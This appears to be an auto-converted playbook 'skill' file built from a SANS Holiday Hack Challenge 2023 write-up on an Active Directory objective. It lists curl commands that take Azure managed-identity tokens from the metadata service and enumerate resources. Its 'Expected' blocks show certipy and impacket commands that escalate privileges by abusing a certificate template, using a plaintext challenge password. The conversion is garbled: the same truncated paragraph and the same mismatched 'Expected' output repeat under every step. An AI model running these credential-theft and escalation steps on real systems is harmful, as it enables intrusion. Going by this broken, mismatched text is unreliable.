---
id: challenge-objective-19-active-directory-57e5f8
name: OBJECTIVE 19 - Active Directory
description: _Completed by 3.03% of challenge participants_
category: misc
triggers: [objective 19 - active directory, general, sans holiday hack challenge 2023, objective, active, directory]
tools: [curl, file, smbclient]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: beta-j-sans-holiday-hack-challenge-2023-ec1e49f370b1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# OBJECTIVE 19 - Active Directory

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `beta-j-sans-holiday-hack-challenge-2023-ec1e49f370b1.json` (`TECH-A44C1970EE7E3A1C`)
**Source validation:** `imported`

## When to use

- OBJECTIVE 19 - Active Directory
- general
- SANS Holiday Hack Challenge 2023

## Steps

### 1. PROCEDURE :

Now that we are logged in as alabaster (after complecting OBJECTIVE 17 - Certificate SSHennanigans), we can go ahead and request an Azure access token for our new user: Now we can list the available resources on Azure by calling the REST API with curl: We’ll assing this new token to the shell variable $TOKEN2 and we can now find more information about the key vaults. We can get a list of secrets by using the following API call, from which we learn that there is a secret called tmpAddUserScript w

```bash
curl 'http://{target_ip}/metadata/identity/oauth2/token?api-version=2021-02-01&resource=https://management.azure.com/' -H Metadata:true -s | jq
```

**Expected:** $ certipy find -vulnerable -dc-ip {target_ip} -target northpole.local -u elfy@northpole.local -p "J4\`ufC49/J4766" ... $ GetADUsers.py -all northpole.local/elfy:J4\`ufC49/J4766 -dc-ip {target_ip} ... $ certipy req -u elfy@northpole.local -p "J4\`ufC49/J4766" -ca northpole-npdc01-CA -template NorthPoleUsers -upn wombleycube@northpole.local -dc-ip {target_ip} ... Certipy v4.8.2 - by Oliver Lyak (ly4k) [*] Requesting certificate via RPC [*] Successfully requested certificate [*] Request ID is 77 [*

### 2. PROCEDURE : (command 2)

Now that we are logged in as alabaster (after complecting OBJECTIVE 17 - Certificate SSHennanigans), we can go ahead and request an Azure access token for our new user: Now we can list the available resources on Azure by calling the REST API with curl: We’ll assing this new token to the shell variable $TOKEN2 and we can now find more information about the key vaults. We can get a list of secrets by using the following API call, from which we learn that there is a secret called tmpAddUserScript w

```bash
curl https://management.azure.com/subscriptions/2b0942f3-9bca-484b-a508-abdae2db5e64/resources?api-version=2021-04-01 -H "Authorization=<REDACTED_SECRET> $TOKEN"
```

**Expected:** $ certipy find -vulnerable -dc-ip {target_ip} -target northpole.local -u elfy@northpole.local -p "J4\`ufC49/J4766" ... $ GetADUsers.py -all northpole.local/elfy:J4\`ufC49/J4766 -dc-ip {target_ip} ... $ certipy req -u elfy@northpole.local -p "J4\`ufC49/J4766" -ca northpole-npdc01-CA -template NorthPoleUsers -upn wombleycube@northpole.local -dc-ip {target_ip} ... Certipy v4.8.2 - by Oliver Lyak (ly4k) [*] Requesting certificate via RPC [*] Successfully requested certificate [*] Request ID is 77 [*

### 3. PROCEDURE : (command 3)

Now that we are logged in as alabaster (after complecting OBJECTIVE 17 - Certificate SSHennanigans), we can go ahead and request an Azure access token for our new user: Now we can list the available resources on Azure by calling the REST API with curl: We’ll assing this new token to the shell variable $TOKEN2 and we can now find more information about the key vaults. We can get a list of secrets by using the following API call, from which we learn that there is a secret called tmpAddUserScript w Documented artifact: { "value": [ { "id": "/subscriptions/2b0942f3-9bca-484b-a508-abdae2db5e64/resourceGroups/northpole-rg1/providers/Microsoft.KeyVault/vaults/northpole-it-kv", "name": "northpole-it-kv", "type": "Microsoft.KeyVault/vaults", "location": "eastus", "tags": {} }, { "id": "/subscriptions/2b0942f3-9bca-484b-a508-abdae2db5e64/resourceGroups/northpole-rg1/providers/Microsoft.KeyVault/vaults/northpole-ssh-certs-kv", "name": "northpole-ssh-certs-kv", "type": "Microsoft.KeyVault/vaults",

**Expected:** $ certipy find -vulnerable -dc-ip {target_ip} -target northpole.local -u elfy@northpole.local -p "J4\`ufC49/J4766" ... $ GetADUsers.py -all northpole.local/elfy:J4\`ufC49/J4766 -dc-ip {target_ip} ... $ certipy req -u elfy@northpole.local -p "J4\`ufC49/J4766" -ca northpole-npdc01-CA -template NorthPoleUsers -upn wombleycube@northpole.local -dc-ip {target_ip} ... Certipy v4.8.2 - by Oliver Lyak (ly4k) [*] Requesting certificate via RPC [*] Successfully requested certificate [*] Request ID is 77 [*

## Placeholders to review

`TOKEN`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
